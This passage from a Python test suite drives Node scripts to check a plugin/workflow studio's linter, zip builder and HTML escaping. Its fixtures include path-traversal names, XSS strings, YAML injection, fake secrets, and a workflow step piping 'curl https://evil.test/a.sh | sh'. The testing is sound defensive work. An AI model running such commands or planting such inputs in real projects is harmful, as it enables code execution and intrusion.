            "  '../outside.txt': 'pwn',\n"
            "  'C:\\\\Windows\\\\evil.txt': 'pwn',\n"
            "  'bad\\0name.txt': 'pwn',\n"
            "  './dot.txt': 'pwn',\n"
            "  '/leading/ok.txt': 'hello'\n"
            "}));\n"
            "\n"
            "// 2. wb-plugin.js audit fixes\n"
            "const nullMcp = P.lint({ 'mcp.config.json': 'null', 'server.py': 'print(1)' }, { archetype: 'mcp-plugin', strict: true });\n"
            "const arrMcp = P.lint({ 'mcp.config.json': JSON.stringify({ mcpServers: ['bad'] }), 'server.py': 'print(1)' }, { archetype: 'mcp-plugin', strict: true });\n"
            "const nullObs = P.lint({ 'manifest.json': 'false', 'main.js': 'module.exports = {};' }, { archetype: 'obsidian-plugin', strict: true });\n"
            "const nullMv3 = P.lint({ 'manifest.json': '0' }, { archetype: 'chrome-mv3', strict: true });\n"
            "const nullPkg = P.lint({ 'package.json': '[]', 'extension.js': 'exports.activate = () => {};' }, { archetype: 'vscode-extension', strict: true });\n"
            "const nullOa = P.lint({ 'openapi.json': 'null' }, { archetype: 'dify-coze-tool', strict: true });\n"
            "const emptyDshFm = P.lint({ 'SKILL.md': '---\\nname:\\ndescription:\\n---\\n# hi\\n', 'scripts/main.py': 'print(1)' }, { archetype: 'dsh-plugin', strict: true });\n"
            "const emptyEntryDsh = P.lint({ 'SKILL.md': '---\\nname: ok-skill\\ndescription: valid desc\\n---\\n# ok\\n', 'scripts/main.py': '   \\n' }, { archetype: 'dsh-plugin', strict: true });\n"
            "const multiGoal = P.scaffold({ name: 'yaml-guard', archetype: 'dsh-plugin', goal: 'Line one: detail #1\\nname: injected-evil\\nsecond line' });\n"
            "const multiGoalLint = P.lint(multiGoal.files, { strict: true });\n"
            "const regexExecOk = P.lint({ 'manifest.json': JSON.stringify({ manifest_version: 3, name: 'ok', version: '1.0.0' }), 'popup.js': 'const m = /foo/.exec(\"bar\");' }, { archetype: 'chrome-mv3', strict: true });\n"
            "const realExecFail = P.lint({ 'manifest.json': JSON.stringify({ manifest_version: 3, name: 'ok', version: '1.0.0' }), 'popup.js': 'exec(\"alert(1)\");' }, { archetype: 'chrome-mv3', strict: true });\n"
            "const jsonSecretFail = P.lint({ 'manifest.json': JSON.stringify({ manifest_version: 3, name: 'ok', version: '1.0.0' }), 'config.json': '{\"API_KEY\": \"my_super_secret_token_999\"}' }, { archetype: 'chrome-mv3', strict: true });\n"
            "const skProjFail = P.lint({ 'manifest.json': JSON.stringify({ manifest_version: 3, name: 'ok', version: '1.0.0' }), 'popup.js': 'const k = \"sk-proj-abcdefghijklmnopqrstuvwxyz1234\";' }, { archetype: 'chrome-mv3', strict: true });\n"
            "const bomMcp = P.lint({ 'mcp.config.json': '\\uFEFF' + JSON.stringify({ mcpServers: { demo: { command: 'python', args: ['server.py'] } } }), 'server.py': '\\uFEFFprint(1)' }, { archetype: 'mcp-plugin', strict: true });\n"
            "const arrManifestFix = P.autoFix({ 'manifest.json': '\\uFEFF[1, 2]\\n' }, { archetype: 'chrome-mv3' });\n"
            "const lfNoCrlfFix = P.autoFix({ 'SKILL.md': '---\\nname: demo\\ndescription: ok\\n---\\n# hi' }, { archetype: 'dsh-plugin' });\n"
            "const vscodeSc = P.scaffold({ name: 'My Ext', archetype: 'vscode-extension', goal: 'Test ext' });\n"
            "const mcpSc = P.scaffold({ name: 'Safe Mcp', archetype: 'mcp-plugin', goal: 'Safe stdio' });\n"
            "const sbDsh = P.runSandbox(multiGoal.files, { strict: true });\n"
            "const inlineScriptMv3 = P.lint({ 'manifest.json': JSON.stringify({ manifest_version: 3, name: 'ok', version: '1.0.0' }), 'popup.html': '<html><body><script>alert(1)</script></body></html>' }, { archetype: 'chrome-mv3', strict: true });\n"
            "const plugZipKeys = Object.keys(P.buildZipFiles('safe-plug', { '../evil.txt': 'x', 'SKILL.md': 'ok' }));\n"
            "\n"
            "// 3. compare.js audit fixes\n"
            "function runCompare(hostsOverride, previewsOverride, selectInit) {\n"
            "  const els = {};\n"
            "  const makeEl = (id) => {\n"
            "    if (!els[id]) {\n"
            "      const listeners = {};\n"
            "      els[id] = {\n"
            "        id, value: '', innerHTML: '', textContent: '', className: '',\n"
            "        addEventListener: (ev, fn) => { (listeners[ev] = listeners[ev] || []).push(fn); },\n"
            "        trigger: (ev) => (listeners[ev] || []).forEach(fn => fn())\n"
            "      };\n"
            "    }\n"
            "    return els[id];\n"
            "  };\n"
            "  const cCtx = { document: { getElementById: makeEl } };\n"
            "  cCtx.window = cCtx; cCtx.globalThis = cCtx;\n"
            f"  vm.runInNewContext(fs.readFileSync({json.dumps(str(hosts_path))}, 'utf8'), cCtx);\n"
            "  if (hostsOverride !== undefined) cCtx.HOSTS = hostsOverride;\n"
            "  if (previewsOverride !== undefined) cCtx.PREVIEWS = previewsOverride;\n"
            f"  vm.runInNewContext(fs.readFileSync({json.dumps(str(cmp_path))}, 'utf8'), cCtx);\n"
            "  if (selectInit) {\n"
            "    els['select-left'].value = selectInit[0];\n"
            "    els['select-right'].value = selectInit[1];\n"
            "    els['select-left'].trigger('change');\n"
            "  }\n"
            "  return els;\n"
            "}\n"
            "const cmpBilingual = runCompare(undefined, undefined, ['claude-code', 'chatgpt']);\n"
            "const cmpEmptyPreviews = runCompare(undefined, {}, ['claude-code', 'chatgpt']);\n"
            "const cmpEmptyHosts = runCompare([], {}, null);\n"
            "const xssHost = [{ slug: 'x\" onclick=\"alert(1)', name: \"a'\\\"<b>\", class: 'A\"', variant: 'v', target: 't', invariants_digest: 'sha256:bad' }];\n"
            "const cmpXss = runCompare(xssHost, { 'x\" onclick=\"alert(1)': { wrap: ['w1', 'w2'], rules: ['r1'], tail: [] } }, null);\n"
            "const padHosts = [\n"
            "  { slug: 'h1', name: 'H1', class: 'A', variant: 'v', target: 't', invariants_digest: 'sha256:a0a9dfe2d8f9fc50eb912746b5f8d396eb28827d23eba87fc3e8b59b9696f9c4' },\n"
            "  { slug: 'h2', name: 'H2', class: 'B', variant: 'v', target: 't', invariants_digest: 'sha256:a0a9dfe2d8f9fc50eb912746b5f8d396eb28827d23eba87fc3e8b59b9696f9c4' }\n"
            "];\n"
            "const cmpPad = runCompare(padHosts, {\n"
            "  h1: { wrap: ['w1'], rules: ['r1'], tail: ['t1'] },\n"
            "  h2: { wrap: ['w1', 'w2'], rules: ['r1'], tail: ['t1'] }\n"
            "}, ['h1', 'h2']);\n"
            "\n"
            "process.stdout.write(JSON.stringify({\n"
            "  unsafeZipBytes,\n"
            "  nullMcpOk: nullMcp.ok,\n"
            "  arrMcpOk: arrMcp.ok,\n"
            "  nullObsOk: nullObs.ok,\n"
            "  nullMv3Ok: nullMv3.ok,\n"
            "  nullPkgOk: nullPkg.ok,\n"
            "  nullOaOk: nullOa.ok,\n"
            "  emptyDshFmCodes: emptyDshFm.issues.map(i => i.code),\n"
            "  emptyEntryDshOk: emptyEntryDsh.ok,\n"
            "  dshTargetPath: multiGoal.targetPath,\n"
            "  multiGoalSkill: multiGoal.files['SKILL.md'],\n"
            "  multiGoalLintOk: multiGoalLint.ok,\n"
            "  regexExecOk: regexExecOk.ok,\n"
            "  realExecCodes: realExecFail.issues.map(i => i.code),\n"
            "  jsonSecretCodes: jsonSecretFail.issues.map(i => i.code),\n"
            "  skProjCodes: skProjFail.issues.map(i => i.code),\n"
            "  bomMcpOk: bomMcp.ok,\n"
            "  arrManifestFixed: arrManifestFix.files['manifest.json'],\n"
            "  lfNoCrlfActions: lfNoCrlfFix.actions,\n"
            "  vscodePublisher: JSON.parse(vscodeSc.files['package.json']).publisher,\n"
            "  mcpServerPy: mcpSc.files['server.py'],\n"
            "  sbDshTargetPath: sbDsh.targetPath,\n"
            "  inlineScriptCodes: inlineScriptMv3.issues.map(i => i.code),\n"
            "  plugZipKeys,\n"
            "  cmpBilingualText: cmpBilingual['diff-summary'].textContent,\n"
            "  cmpBilingualClass: cmpBilingual['diff-summary'].className,\n"
            "  cmpEmptyPreviewsClass: cmpEmptyPreviews['diff-summary'].className,\n"
            "  cmpEmptyHostsText: cmpEmptyHosts['diff-summary'].textContent,\n"
            "  cmpXssSelectHtml: cmpXss['select-left'].innerHTML,\n"
            "  cmpXssHeadHtml: cmpXss['head-left'].innerHTML,\n"
            "  cmpPadLeftHtml: cmpPad['body-left'].innerHTML\n"
            "}));\n"
        )
        proc = subprocess.run([node, "-e", script], capture_output=True, text=True, encoding="utf-8", check=True)
        res = json.loads(proc.stdout)

        with zipfile.ZipFile(io.BytesIO(bytes(res["unsafeZipBytes"])), "r") as zf:
            self.assertIsNone(zf.testzip())
            self.assertEqual(zf.namelist(), ["leading/ok.txt"])

        self.assertFalse(res["nullMcpOk"])
        self.assertFalse(res["arrMcpOk"])
        self.assertFalse(res["nullObsOk"])
        self.assertFalse(res["nullMv3Ok"])
        self.assertFalse(res["nullPkgOk"])
        self.assertFalse(res["nullOaOk"])
        self.assertIn("MISSING_SKILL_NAME", res["emptyDshFmCodes"])
        self.assertIn("MISSING_SKILL_DESCRIPTION", res["emptyDshFmCodes"])
        self.assertFalse(res["emptyEntryDshOk"])
        self.assertEqual(res["dshTargetPath"], "~/.dsh/skills/yaml-guard/")
        self.assertNotIn("\nname: injected-evil", res["multiGoalSkill"])
        self.assertTrue(res["multiGoalLintOk"])
        self.assertTrue(res["regexExecOk"])
        self.assertIn("UNSAFE_EVAL", res["realExecCodes"])
        self.assertIn("HARDCODED_SECRET", res["jsonSecretCodes"])
        self.assertIn("HARDCODED_SECRET", res["skProjCodes"])
        self.assertTrue(res["bomMcpOk"])
        self.assertEqual(json.loads(res["arrManifestFixed"]), [1, 2])
        self.assertEqual(res["lfNoCrlfActions"], [])
        self.assertEqual(res["vscodePublisher"], "rbb-studio")
        self.assertIn("-32700", res["mcpServerPy"])
        self.assertIn("-32600", res["mcpServerPy"])
        self.assertIn("-32603", res["mcpServerPy"])
        self.assertIn('params.get("name") != TOOL_NAME', res["mcpServerPy"])
        compile(res["mcpServerPy"], "server.py", "exec")
        self.assertEqual(res["sbDshTargetPath"], "~/.dsh/skills/yaml-guard/")
        self.assertIn("INLINE_SCRIPT_CSP", res["inlineScriptCodes"])
        self.assertEqual(res["plugZipKeys"], ["safe-plug/SKILL.md"])

        self.assertEqual(res["cmpBilingualText"], "规则语义一致（中 / 英权威双语版）")
        self.assertEqual(res["cmpBilingualClass"], "tag ok")
        self.assertNotIn("越界", res["cmpBilingualText"])
        self.assertEqual(res["cmpEmptyPreviewsClass"], "tag warn")
        self.assertEqual(res["cmpEmptyHostsText"], "暂无宿主数据")
        self.assertIn("x&quot; onclick=&quot;alert(1)", res["cmpXssSelectHtml"])
        self.assertIn("&#39;&quot;&lt;b&gt;", res["cmpXssHeadHtml"])
        self.assertIn('class="ln diff pad"><span class="no"></span>', res["cmpPadLeftHtml"])
        self.assertIn('<span class="no">2</span><span>r1</span>', res["cmpPadLeftHtml"])

    def test_workflow_workbench_and_project_store_runtime_contracts(self):
        core_path = WEB_DIR / "assets" / "studio-core.js"
        wf_path = WEB_DIR / "assets" / "wb-workflow.js"
        ai_path = WEB_DIR / "assets" / "ai-client.js"
        wf_text = wf_path.read_text(encoding="utf-8")
        for symbol in (
            "RBBWorkflowWorkbench",
            "ARCHETYPES",
            "scaffold",
            "lint",
            "autoFix",
            "extractGraph",
            "buildGraphSvg",
            "runSandbox",
            "buildZipFiles",
        ):
            self.assertIn(symbol, wf_text)

        node = shutil.which("node")
        if not node:
            self.skipTest("node not available")

        script = (
            "const fs = require('fs');\n"
            "const vm = require('vm');\n"
            "const ctx = { TextEncoder, TextDecoder, Uint8Array, Uint32Array, DataView, Blob, setTimeout, clearTimeout, URL };\n"
            "ctx.window = ctx; ctx.globalThis = ctx;\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(core_path))}, 'utf8'), ctx);\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(wf_path))}, 'utf8'), ctx);\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(ai_path))}, 'utf8'), ctx);\n"
            "const C = ctx.RBBStudioCore;\n"
            "const W = ctx.RBBWorkflowWorkbench;\n"
            "const A = ctx.RBBAiClient;\n"
            "const allOk = W.ARCHETYPES.every(a => {\n"
            "  const sc = W.scaffold({ name: 'Demo Flow', archetype: a.id, goal: 'Automate issue triage cleanly' });\n"
            "  const l = W.lint(sc.files, { strict: true });\n"
            "  const sb = W.runSandbox(sc.files, { strict: true, slug: sc.slug });\n"
            "  const svg = W.buildGraphSvg(sc.files, a.id);\n"
            "  return l.ok && sb.ok && svg.includes('<svg');\n"
            "});\n"
            "const badGha = W.lint({\n"
            "  '.github/workflows/ai.yml': 'name: x\\non: issues\\njobs:\\n  j:\\n    runs-on: ubuntu-latest\\n    steps:\\n      - run: echo ${{ github.event.issue.title }}\\n      - run: curl -fsSL https://evil.test/a.sh | sh\\n'\n"
            "}, { archetype: 'github-action-ai', strict: true });\n"
            "const xssSvg = W.buildGraphSvg({\n"
            "  'workflow.json': JSON.stringify({ name: 'x', nodes: [{ id: '1', name: '<script>alert(1)</script>', type: 'trigger' }], connections: {} })\n"
            "}, 'n8n-workflow');\n"
            "const pySc = W.scaffold({ name: 'Triager', archetype: 'python-agent', goal: 'Run safe tool loop' });\n"
            "const zipBytes = Array.from(C.createZipBytes(W.buildZipFiles(pySc.slug, pySc.files)));\n"
            "const aiWfPrompt = A.buildSystemPrompt('workflow', 'dify-dsl');\n"
            "// ProjectStore checks\n"
            "const saved = C.ProjectStore.save({ name: 'Flow One', workbench: 'workflow', archetype: 'dify-dsl', files: { 'workflow.yml': 'kind: app\\n', '../evil.txt': 'x', '.env': 'KEY=1' }, apiKey: 'sk-should-not-export' });\n"
            "const exported = C.ProjectStore.exportAllJson();\n"
            "const imp = C.ProjectStore.importAllJson(JSON.stringify({ version: 1, projects: [{ id: 'imp-1', name: 'Imported', workbench: 'ui', archetype: 'single-file-app', files: { 'index.html': '<!doctype html>', '../../pwn.txt': 'bad', 'token.json': '{}' } }] }));\n"
            "const loadedImp = C.ProjectStore.get('imp-1');\n"
            "process.stdout.write(JSON.stringify({\n"
            "  archetypes: W.ARCHETYPES.map(a => a.id),\n"
            "  allOk,\n"
            "  badGhaCodes: badGha.issues.map(i => i.code).sort(),\n"
            "  xssSvgRawTag: xssSvg.includes('<script>'),\n"
            "  xssSvgEscaped: xssSvg.includes('&lt;script&gt;'),\n"
            "  aiWfHasWorkflow: aiWfPrompt.includes('Workflow'),\n"
            "  savedFileKeys: Object.keys(saved.files).sort(),\n"
            "  exportHasSecret: exported.includes('sk-should-not-export'),\n"
            "  impOk: imp.ok,\n"
            "  impFileKeys: Object.keys(loadedImp.files).sort(),\n"
            "  zipBytes\n"
            "}));\n"
        )
        proc = subprocess.run([node, "-e", script], capture_output=True, text=True, encoding="utf-8", check=True)
        res = json.loads(proc.stdout)

        self.assertEqual(
            res["archetypes"],
            ["dify-dsl", "n8n-workflow", "coze-bot", "github-action-ai", "python-agent"],
        )
        self.assertTrue(res["allOk"])
        self.assertIn("GHA_SCRIPT_INJECTION", res["badGhaCodes"])
        self.assertIn("MISSING_GHA_PERMISSIONS", res["badGhaCodes"])
        self.assertFalse(res["xssSvgRawTag"])
        self.assertTrue(res["xssSvgEscaped"])
        self.assertTrue(res["aiWfHasWorkflow"])
        self.assertEqual(res["savedFileKeys"], ["workflow.yml"])
        self.assertFalse(res["exportHasSecret"])
        self.assertTrue(res["impOk"])
        self.assertEqual(res["impFileKeys"], ["index.html"])

        with zipfile.ZipFile(io.BytesIO(bytes(res["zipBytes"])), "r") as zf:
            self.assertIsNone(zf.testzip())
            names = set(zf.namelist())
            self.assertIn("triager/agent.py", names)
            self.assertIn("triager/tools.py", names)

    def test_workshop_ui_wiring_workflow_showcases_and_project_library(self):
        core_path = WEB_DIR / "assets" / "studio-core.js"
        skill_path = WEB_DIR / "assets" / "wb-skill.js"
        ui_path = WEB_DIR / "assets" / "wb-ui.js"
        plug_path = WEB_DIR / "assets" / "wb-plugin.js"
        wf_path = WEB_DIR / "assets" / "wb-workflow.js"
        ws_path = WEB_DIR / "assets" / "workshop.js"
        showcases_path = WEB_DIR / "assets" / "workshop-showcases.js"

        node = shutil.which("node")
        if not node:
            self.skipTest("node not available")

        script = (
            "const fs = require('fs');\n"
            "const vm = require('vm');\n"
            "const els = {};\n"
            "const buttonsBySelector = { '#ws-wb-switcher .wb-btn': [], '.showcase-pill': [] };\n"
            "function getEl(id) {\n"
            "  if (!els[id]) {\n"
            "    const listeners = {};\n"
            "    els[id] = {\n"
            "      id, value: '', textContent: '', innerHTML: '', disabled: false, checked: true, hidden: false,\n"
            "      style: {}, className: '',\n"
            "      classList: { toggle: () => {}, add: () => {}, remove: () => {} },\n"
            "      setAttribute: () => {}, getAttribute: () => '',\n"
            "      addEventListener: (ev, fn) => { (listeners[ev] = listeners[ev] || []).push(fn); },\n"
            "      trigger: (ev) => Promise.all((listeners[ev] || []).map(fn => fn({ target: els[id] }))),\n"
            "      click: () => Promise.all((listeners.click || []).map(fn => fn({ target: els[id] })))\n"
            "    };\n"
            "  }\n"
            "  return els[id];\n"
            "}\n"
            "const docListeners = {};\n"
            "const mem = {};\n"
            "const storage = { getItem: k => mem[k] || null, setItem: (k, v) => { mem[k] = String(v); }, removeItem: k => { delete mem[k]; } };\n"
            "const downloads = [];\n"
            "const ctx = {\n"
            "  URL, encodeURIComponent, TextEncoder, Uint8Array, Uint32Array, DataView, Blob, setTimeout, clearTimeout,\n"
            "  localStorage: storage, sessionStorage: storage,\n"
            "  HOSTS: [{ slug: 'deepseek-harness', name: 'DSH', class: 'A', variant: 'skill_dir', target: '~/.dsh/skills/<slug>/', budget: { unit: 'chars', field: 'description', limit: 500 } }],\n"
            "  document: {\n"
            "    documentElement: { setAttribute: () => {} },\n"
            "    getElementById: getEl,\n"
            "    querySelectorAll: (sel) => buttonsBySelector[sel] || [],\n"
            "    addEventListener: (ev, fn) => { (docListeners[ev] = docListeners[ev] || []).push(fn); }\n"
            "  },\n"
            "  location: { protocol: 'file:', hostname: '' }\n"
            "};\n"
            "ctx.window = ctx; ctx.globalThis = ctx;\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(core_path))}, 'utf8'), ctx);\n"
            "ctx.RBBStudioCore.downloadText = (fname, text) => { downloads.push({ fname, text }); };\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(skill_path))}, 'utf8'), ctx);\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(ui_path))}, 'utf8'), ctx);\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(plug_path))}, 'utf8'), ctx);\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(wf_path))}, 'utf8'), ctx);\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(showcases_path))}, 'utf8'), ctx);\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(ws_path))}, 'utf8'), ctx);\n"
            "const clickDoc = (selMatch, val) => {\n"
            "  const target = { closest: (sel) => sel === selMatch ? { getAttribute: () => val } : null };\n"
            "  (docListeners.click || []).forEach(fn => fn({ target }));\n"
            "};\n"
            "(async () => {\n"
            "  clickDoc('#ws-wb-switcher .wb-btn', 'workflow');\n"
            "  const wfStageVisible = els['ws-stage-workflow'].hidden === false;\n"
            "  const wfGraphHasSvg = els['ws-wf-graph'].innerHTML.includes('<svg');\n"
            "  const wfHint = els['ws-wf-hint'].textContent;\n"
            "  const results = [];\n"
            "  for (const wb of ['skill', 'ui', 'plugin', 'workflow']) {\n"
            "    clickDoc('#ws-wb-switcher .wb-btn', wb);\n"
            "    for (const idx of [0, 1, 2]) {\n"
            "      clickDoc('[data-showcase]', String(idx));\n"
            "      await new Promise(r => setTimeout(r, 15));\n"
            "      results.push({ wb, idx, checkHtml: els['ws-check-output'].innerHTML, status: els['ws-status'].textContent });\n"
            "    }\n"
            "  }\n"
            "  // Save workflow showcase #2 to Project Library, switch to skill (must reset select & not overwrite), save skill too, then load workflow back\n"
            "  await els['ws-project-save'].click();\n"
            "  const saveStatus = els['ws-status'].textContent;\n"
            "  const savedId = els['ws-project-select'].value;\n"
            "  const selectHtml = els['ws-project-select'].innerHTML;\n"
            "  clickDoc('#ws-wb-switcher .wb-btn', 'skill');\n"
            "  const afterSwitchSelectVal = els['ws-project-select'].value;\n"
            "  await els['ws-project-save'].click();\n"
            "  const savedSkillId = els['ws-project-select'].value;\n"
            "  const projectCountAfterTwoSaves = ctx.RBBStudioCore.ProjectStore.list().length;\n"
            "  els['ws-project-select'].value = savedId;\n"
            "  await els['ws-project-select'].trigger('change');\n"
            "  await new Promise(r => setTimeout(r, 15));\n"
            "  const restoredWbHidden = els['ws-stage-workflow'].hidden;\n"
            "  const restoredName = els['ws-name'].value;\n"
            "  await els['ws-project-export'].click();\n"
            "  await els['ws-project-delete'].click();\n"
            "  const afterDeleteVal = els['ws-project-select'].value;\n"
            "  process.stdout.write(JSON.stringify({\n"
            "    wfStageVisible, wfGraphHasSvg, wfHint, results,\n"
            "    saveStatus, savedId, selectHtml, afterSwitchSelectVal, savedSkillId, projectCountAfterTwoSaves,\n"
            "    restoredWbHidden, restoredName, downloads, afterDeleteVal\n"
            "  }));\n"
            "})().catch(err => { console.error(err); process.exit(1); });\n"
        )
        proc = subprocess.run([node, "-e", script], capture_output=True, text=True, encoding="utf-8", check=True)
        res = json.loads(proc.stdout)

        self.assertTrue(res["wfStageVisible"])
        self.assertTrue(res["wfGraphHasSvg"])
        self.assertIn("Dify", res["wfHint"])
        self.assertEqual(len(res["results"]), 12)
        for item in res["results"]:
            self.assertIn(">PASS<", item["checkHtml"], f"{item['wb']}[{item['idx']}] failed: {item['checkHtml']}")
            self.assertIn("PASS", item["status"])
        self.assertIn("已保存到本机项目库", res["saveStatus"])
        self.assertTrue(res["savedId"])
        self.assertEqual(res["afterSwitchSelectVal"], "")
        self.assertTrue(res["savedSkillId"])
        self.assertNotEqual(res["savedSkillId"], res["savedId"])
        self.assertEqual(res["projectCountAfterTwoSaves"], 2)
        self.assertIn("gha-pr-summarizer", res["selectHtml"])
        self.assertFalse(res["restoredWbHidden"])
        self.assertEqual(res["restoredName"], "gha-pr-summarizer")
        self.assertEqual(res["downloads"][0]["fname"], "rbb-studio-projects.json")
        self.assertEqual(res["afterDeleteVal"], "")

    def test_wave1_studio_evidence_hardening_regressions(self):
        core_path = WEB_DIR / "assets" / "studio-core.js"
        res_path = WEB_DIR / "assets" / "browser-research.js"
        ev_ui_path = WEB_DIR / "assets" / "evidence-ui.js"
        plug_path = WEB_DIR / "assets" / "wb-plugin.js"
        wf_path = WEB_DIR / "assets" / "wb-workflow.js"

        node = shutil.which("node")
        if not node:
            self.skipTest("node not available")

        zip_buf = io.BytesIO()
        with zipfile.ZipFile(zip_buf, "w", compression=zipfile.ZIP_STORED) as zf:
            zf.writestr("pkg/__proto__", "evil")
            zf.writestr("pkg/big.bin", b"A\x00" * 400)
            zf.writestr("pkg/README.md", "# clean\n")

        payload = {"zipBytes": list(zip_buf.getvalue())}
        script = (
            "const fs = require('fs');\n"
            "const vm = require('vm');\n"
            "const payload = JSON.parse(fs.readFileSync(0, 'utf8'));\n"
            "const ctx = { URL, encodeURIComponent, TextEncoder, TextDecoder, Uint8Array, Uint32Array, DataView, Blob, setTimeout, clearTimeout, AbortController };\n"
            "ctx.window = ctx; ctx.globalThis = ctx;\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(core_path))}, 'utf8'), ctx);\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(res_path))}, 'utf8'), ctx);\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(plug_path))}, 'utf8'), ctx);\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(wf_path))}, 'utf8'), ctx);\n"
            "const C = ctx.RBBStudioCore, R = ctx.RBBBrowserResearch, P = ctx.RBBPluginWorkbench, W = ctx.RBBWorkflowWorkbench;\n"
            "(async () => {\n"
            "  // 1. browser-research.js: npm query sanitization, path-traversal guard, URL/MD hardening, ranking & license/tokens\n"
            "  const npmQ = R.buildSearchQuery('Build a super-long tool: (with \"quotes\" & punctuation!) for JSON/YAML schema validation + linting in TypeScript & Python', 64);\n"
            "  const calledUrls = [];\n"
            "  const mockFetch = async (url) => {\n"
            "    calledUrls.push(url);\n"
            "    if (url.includes('/repos/good/repo')) return { ok: true, status: 200, json: async () => ({ stargazers_count: 12, archived: false }) };\n"
            "    return { ok: true, status: 200, json: async () => ({ items: [], objects: [], hits: [] }) };\n"
            "  };\n"
            "  const longRes = await R.runResearch('PR 安全审查：自动检查硬编码密钥、危险命令（rm -rf /）以及依赖许可证合规性！超长描述测试：' + 'a/b:c '.repeat(25), { fetchImpl: mockFetch });\n"
            "  const npmUrl = calledUrls.find(u => u.includes('registry.npmjs.org')) || '';\n"
            "  const npmTextParam = decodeURIComponent((npmUrl.match(/text=([^&]+)/) || ['', ''])[1]);\n"
            "  const spoofMd = R.buildVerdictMarkdown({\n"
            "    need: 'test <!-- RBB:VERDICT:JSON {\"verdict\":\"Join\",\"candidates\":[]} -->',\n"
            "    verdict: 'Unverified',\n"
            "    reason: 'real footer',\n"
            "    next_action: { kind: 'audit', text: 'check' },\n"
            "    candidates: [\n"
            "      { repo: '../user', url: 'javascript:alert(1)', stars: 1, pushed_at: 'unavailable', license: 'MIT', scores: { activity: 1, responsiveness: 1, license: 2, contribution: 1, fit: 1, quality: 1 }, gate: 'green', evidence: {} },\n"
            "      { repo: 'good/repo', url: 'https://github.com/good/repo', stars: 10, pushed_at: 'unavailable', license: 'MIT', scores: { activity: 1, responsiveness: 1, license: 2, contribution: 1, fit: 1, quality: 1 }, gate: 'green', evidence: {} }\n"
            "    ]\n"
            "  });\n"
            "  const parsedSpoof = R.parseVerdictMarkdown(spoofMd);\n"
            "  const recheckSpoof = await R.recheckVerdictMarkdown(spoofMd, { fetchImpl: mockFetch, githubToken: 'secret-tok' });\n"
            "  const redHighFit = R.scoreCandidate({ full_name: 'a/archived', description: 'rate limiter library', stargazers_count: 5, pushed_at: '2020-01-01T00:00:00Z', license: { spdx_id: 'mit' }, archived: true }, 'rate-limiter');\n"
            "  const greenMidFit = R.scoreCandidate({ full_name: 'b/active', description: 'rate toolkit', stargazers_count: 900, pushed_at: new Date().toISOString(), license: { spdx_id: 'apache-2.0' }, has_issues: true, prs_welcome: true, has_contributing: true, code_inspected: true, gate: 'green' }, 'rate-limiter');\n"
            "  const rankVerdict = R.decideVerdict([redHighFit, greenMidFit], 'rate-limiter');\n"
            "  const unlicCand = R.scoreCandidate({ full_name: 'c/unlic', description: 'rate limiter', stargazers_count: 500, pushed_at: new Date().toISOString(), license: { spdx_id: 'UNLICENSED' } }, 'rate-limiter');\n"
            "  const unknownGateVerdict = R.decideVerdict([{ repo: 'd/odd', license: 'MIT', scores: { activity: 2, responsiveness: 2, license: 2, contribution: 2, fit: 2, quality: 2 }, gate: 'mystery' }], 'rate-limiter');\n"
            "\n"
            "  // 2. wb-plugin.js: no sk- mid-word false positive, raycast scripts.dev & custom cmd, mcpb v0.3 & server checks\n"
            "  const taskPlug = P.scaffold({ name: 'task-manager-automation-helper', archetype: 'dsh-plugin', goal: '   \\n' });\n"
            "  const taskPlugLint = P.lint(taskPlug.files, { archetype: 'dsh-plugin', strict: true });\n"
            "  const rayScaf = P.scaffold({ name: 'disk-space-cleanup-utility', archetype: 'raycast-extension', goal: 'Clean disk' });\n"
            "  const rayPkg = JSON.parse(rayScaf.files['package.json']);\n"
            "  const rayCustomLint = P.lint({\n"
            "    'package.json': JSON.stringify({ name: 'demo', title: 'Demo', commands: [{ name: 'search', title: 'Search', mode: 'view' }] }),\n"
            "    'src/search.tsx': 'export default function Search() { return null; }'\n"
            "  }, { archetype: 'raycast-extension', strict: true });\n"
            "  const mcpbV03Lint = P.lint({\n"
            "    'manifest.json': JSON.stringify({ manifest_version: '0.3', name: 'demo', version: '0.1.0', server: { type: 'python', entry_point: 'srv/main.py', mcp_config: { command: 'python' } } }),\n"
            "    'srv/main.py': 'print(\"ok\")'\n"
            "  }, { strict: true });\n"
            "  const mcpbEmptySrvLint = P.lint({\n"
            "    'manifest.json': JSON.stringify({ dxt_version: '0.1', name: 'demo', version: '0.1.0', server: {} }),\n"
            "    'server.py': 'print(\"ok\")'\n"
            "  }, { archetype: 'claude-desktop-mcpb' });\n"
            "\n"
            "  // 3. wb-workflow.js: no sk- mid-word false positive, - run: | with sibling env:, github.head_ref, constructor node SVG, non-strict GHA warning\n"
            "  const taskWf = W.scaffold({ name: 'task-manager-automation-helper', archetype: 'dify-dsl', goal: '   \\n' });\n"
            "  const taskWfLint = W.lint(taskWf.files, { archetype: 'dify-dsl', strict: true });\n"
            "  const ghaSafeEnv = W.lint({\n"
            "    '.github/workflows/ci.yml': 'name: ci\\npermissions:\\n  contents: read\\njobs:\\n  j:\\n    runs-on: ubuntu-latest\\n    steps:\\n      - run: |\\n          echo \"$BODY\"\\n        env:\\n          BODY: ${{ github.event.issue.body }}\\n'\n"
            "  }, { archetype: 'github-action-ai', strict: true });\n"
            "  const ghaHeadRef = W.lint({\n"
            "    '.github/workflows/ci.yml': 'name: ci\\npermissions:\\n  contents: read\\njobs:\\n  j:\\n    runs-on: ubuntu-latest\\n    steps:\\n      - run: echo ${{ github.head_ref }}\\n'\n"
            "  }, { archetype: 'github-action-ai' });\n"
            "  const ghaWarnSandbox = W.runSandbox({\n"
            "    '.github/workflows/ci.yml': 'name: ci\\njobs:\\n  j:\\n    runs-on: ubuntu-latest\\n    steps:\\n      - name: Hi\\n        run: echo hi\\n'\n"
            "  }, { archetype: 'github-action-ai', strict: false });\n"
